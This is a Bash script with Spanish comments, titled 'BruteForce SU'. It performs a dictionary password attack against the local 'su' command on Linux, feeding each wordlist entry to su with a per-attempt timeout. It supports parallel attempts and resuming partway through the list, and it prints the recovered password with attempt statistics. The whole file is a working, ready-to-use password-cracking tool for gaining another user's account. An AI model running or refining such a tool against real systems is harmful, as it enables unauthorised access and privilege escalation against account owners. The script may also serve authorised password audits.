#!/usr/bin/env bash
#
# BruteForce SU — Ataque de fuerza bruta por diccionario contra 'su'.
#
# Uso:
#   bash Linux-Su-Force.sh [-t SEGUNDOS] [-j NUM] [-s NUM] USUARIO DICCIONARIO
#
# Códigos de salida:
#   0    Contraseña encontrada
#   1    Error de uso o del entorno (argumentos, fichero, binarios...)
#   2    Diccionario agotado sin encontrar la contraseña
#   130  Interrumpido por el usuario (Ctrl+C / SIGTERM / SIGHUP)
#
# El mecanismo de prueba es el mismo de la versión original (contraseña
# por stdin a 'su' con un timeout por intento); solo se ha hecho seguro
# frente a caracteres especiales y con validaciones previas.

set -u

# ── Configuración por defecto ───────────────────────────────────────────────

readonly TIMEOUT_DEFECTO=0.5
readonly JOBS_DEFECTO=1

INICIO=0                 # Marca de tiempo (segundos) para las estadísticas
contador=0               # Intentos realizados hasta el momento
FICHERO_ENCONTRADO=''    # Fichero temporal donde los hilos escriben el acierto

# ── Colores (solo si la salida es una terminal) ─────────────────────────────

if [[ -t 1 ]]; then
    readonly AMARILLO=$'\e[1;33m'
    readonly ROJO=$'\e[1;31m'
    readonly AZUL=$'\e[1;34m'
    readonly VERDE=$'\e[1;32m'
    readonly RESET=$'\e[0m'
else
    readonly AMARILLO='' ROJO='' AZUL='' VERDE='' RESET=''
fi

# ── Funciones ───────────────────────────────────────────────────────────────

# Ayuda de uso. Se ejecuta si faltan argumentos o se pide con -h.
mostrar_ayuda() {
    echo -e "${AMARILLO}Uso: $0 [-t SEGUNDOS] [-j NUM] [-s NUM] USUARIO DICCIONARIO"
    echo -e "${ROJO}Se deben especificar tanto el nombre de usuario como el archivo de diccionario.${RESET}"
    echo
    echo "Opciones:"
    echo "  -t, --timeout SEGUNDOS  Tiempo máximo por intento (por defecto: ${TIMEOUT_DEFECTO})."
    echo "  -j, --jobs NUM          Contraseñas probadas en paralelo (por defecto: ${JOBS_DEFECTO};"
    echo "                          NUM > 1 requiere bash >= 4.3)."
    echo "  -s, --skip NUM          Omitir las primeras NUM líneas del diccionario (útil para"
    echo "                          reanudar un ataque interrumpido)."
    echo "  -h, --help              Mostrar esta ayuda."
    exit 1
}

# Banner sencillo que se imprime al iniciar el ataque.
imprimir_banner() {
    echo -e "${AZUL}"
    echo "******************************"
    echo "*       BruteForce SU        *"
    echo "******************************"
    echo -e "${RESET}"
}

# Mensaje de error por pantalla y salida con código 1.
error_fatal() {
    echo -e "${ROJO}[!] $*${RESET}" >&2
    exit 1
}

# Resumen de la ejecución: intentos, tiempo y velocidad media.
mostrar_stats() {
    local transcurridos=$(( SECONDS - INICIO ))

    if (( transcurridos <= 0 )); then
        echo -e "${AMARILLO}Estadísticas: ${contador} intentos en menos de 1 segundo.${RESET}"
        return
    fi

    local velocidad
    velocidad=$(awk -v intentos="$contador" -v segundos="$transcurridos" \
        'BEGIN { printf "%.1f", intentos / segundos }')
    echo -e "${AMARILLO}Estadísticas: ${contador} intentos en ${transcurridos}s (${velocidad} intentos/s).${RESET}"
}

# Se ejecuta al pulsar Ctrl+C o al recibir SIGTERM/SIGHUP: detiene los
# intentos pendientes, muestra el resumen y sale con código 130.
finalizar() {
    local pids
    pids=$(jobs -rp 2>/dev/null)
    if [[ -n $pids ]]; then
        # $pids es una lista de PIDs separados por espacios: sin comillas a propósito.
        kill $pids 2>/dev/null
        wait 2>/dev/null
    fi
    echo -e "${ROJO}\nFinalizando el script${RESET}"
    mostrar_stats
    exit 130
}

# Limpieza del fichero temporal de aciertos (se registra como trap EXIT).
limpiar() {
    if [[ -n $FICHERO_ENCONTRADO && -f $FICHERO_ENCONTRADO ]]; then
        rm -f "$FICHERO_ENCONTRADO"
    fi
}

# Devuelve 0 si 'su' acepta la contraseña. La contraseña viaja por stdin
# sin ser interpretada por ningún shell, aunque contenga comillas, $, backticks...
intentar_su() {
    local password=$1
    printf '%s\n' "$password" | timeout "$timeout_seg" su "$usuario" -c 'echo Hello' > /dev/null 2>&1
}

# Intento para el modo paralelo: si acierta, deja la contraseña en el
# fichero temporal; el proceso principal es quien decide parar.
probar_paralelo() {
    local password=$1
    if intentar_su "$password"; then
        printf '%s' "$password" > "$FICHERO_ENCONTRADO"
    fi
}

# Mensaje de éxito y salida (el trap EXIT se encarga de la limpieza).
notificar_exito() {
    local password=$1
    clear
    echo -e "${VERDE}Contraseña encontrada para el usuario $usuario: $password${RESET}"
    mostrar_stats
    exit 0
}

# ── Parseo de argumentos ────────────────────────────────────────────────────

timeout_seg=$TIMEOUT_DEFECTO
num_jobs=$JOBS_DEFECTO
skip=0
usuario=''
diccionario=''

while [[ $# -gt 0 ]]; do
    case "$1" in
        -t|--timeout)
            [[ $# -lt 2 ]] && mostrar_ayuda
            timeout_seg=$2
            shift 2
            ;;
        -j|--jobs)
            [[ $# -lt 2 ]] && mostrar_ayuda
            num_jobs=$2
            shift 2
            ;;
        -s|--skip)
            [[ $# -lt 2 ]] && mostrar_ayuda
            skip=$2
            shift 2
            ;;
        -h|--help)
            mostrar_ayuda
            ;;
        -*)
            error_fatal "Opción desconocida: $1 (usa -h para ver la ayuda)"
            ;;
        *)
            if [[ -z $usuario ]]; then
                usuario=$1
            elif [[ -z $diccionario ]]; then
                diccionario=$1
            else
                mostrar_ayuda
            fi
            shift
            ;;
    esac
done

# ── Validaciones previas ────────────────────────────────────────────────────

[[ -z $usuario || -z $diccionario ]] && mostrar_ayuda

if [[ ! $timeout_seg =~ ^[0-9]+([.][0-9]+)?$ ]]; then
    error_fatal "El timeout debe ser un número positivo (recibido: '$timeout_seg')"
fi

if [[ ! $num_jobs =~ ^[0-9]+$ ]] || (( num_jobs < 1 )); then
    error_fatal "El número de trabajos (-j) debe ser un entero >= 1 (recibido: '$num_jobs')"
fi

if [[ ! $skip =~ ^[0-9]+$ ]]; then
    error_fatal "El número de líneas a omitir (-s) debe ser un entero >= 0 (recibido: '$skip')"
fi

command -v su      >/dev/null 2>&1 || error_fatal "No se encuentra el comando 'su'"
command -v timeout >/dev/null 2>&1 || error_fatal "No se encuentra el comando 'timeout' (paquete coreutils)"
command -v tail    >/dev/null 2>&1 || error_fatal "No se encuentra el comando 'tail' (paquete coreutils)"
command -v mktemp  >/dev/null 2>&1 || error_fatal "No se encuentra el comando 'mktemp'"

if (( num_jobs > 1 )); then
    if (( BASH_VERSINFO[0] < 4 || (BASH_VERSINFO[0] == 4 && BASH_VERSINFO[1] < 3) )); then
        error_fatal "-j/--jobs con NUM > 1 requiere bash 4.3 o superior (tu versión: $BASH_VERSION)"
    fi
fi

[[ -r $diccionario ]] || error_fatal "El diccionario '$diccionario' no existe o no se puede leer"
id "$usuario" >/dev/null 2>&1 || error_fatal "El usuario '$usuario' no existe en el sistema"

# Como root, 'su' no pide contraseña: cualquier intento "funcionaría" y
# los resultados serían engañosos.
if (( EUID == 0 )); then
    error_fatal "Ejecutas el script como root: 'su' no pediría contraseña y los resultados no serían válidos."
fi

# 'grep -c ""' cuenta todas las líneas, incluida una última línea sin salto final.
total=$(grep -c '' "$diccionario")
(( total > 0 )) || error_fatal "El diccionario '$diccionario' está vacío"

(( skip < total )) || error_fatal "-s $skip: el diccionario solo tiene $total líneas, no hay nada que probar"

# ── Ataque ──────────────────────────────────────────────────────────────────

imprimir_banner
echo "Usuario:         $usuario"
echo "Diccionario:     $diccionario ($total contraseñas)"
echo "Timeout/intento: ${timeout_seg}s"
echo "Intentos paralelos: $num_jobs"
if (( skip > 0 )); then
    echo "Omitiendo:       primeras $skip líneas (reanudando)"
fi
echo

FICHERO_ENCONTRADO=$(mktemp) || error_fatal "No se pudo crear el fichero temporal de aciertos"
trap limpiar EXIT

INICIO=$SECONDS
trap finalizar INT TERM HUP

# El '|| [[ -n $password ]]' evita saltarse la última línea si el fichero
# no termina en salto de línea; 'tail -n +N' salta las N-1 primeras líneas.
while IFS= read -r password || [[ -n $password ]]; do
    password=${password%$'\r'}    # Por si el diccionario usa finales de línea de Windows
    (( contador++ ))
    echo "[${contador}/${total}] Probando contraseña: $password"

    if (( num_jobs > 1 )); then
        # Modo paralelo: lanzar el intento en segundo plano y no pasar del
        # límite de trabajos simultáneos.
        probar_paralelo "$password" &
        while (( $(jobs -rp | wc -l) >= num_jobs )); do
            wait -n 2>/dev/null || true
        done
        if [[ -s $FICHERO_ENCONTRADO ]]; then
            password_encontrada=$(< "$FICHERO_ENCONTRADO")
            kill $(jobs -rp) 2>/dev/null    # Lista de PIDs: sin comillas a propósito
            wait 2>/dev/null
            notificar_exito "$password_encontrada"
        fi
    else
        # Modo secuencial (comportamiento por defecto).
        if intentar_su "$password"; then
            notificar_exito "$password"
        fi
    fi
done < <(tail -n "+$(( skip + 1 ))" "$diccionario")

# Última comprobación por si algún intento en segundo plano acertó al final.
wait 2>/dev/null
if [[ -s $FICHERO_ENCONTRADO ]]; then
    notificar_exito "$( < "$FICHERO_ENCONTRADO" )"
fi

echo -e "${ROJO}\nContraseña no encontrada en el diccionario ($contador intentos).${RESET}"
mostrar_stats
exit 2
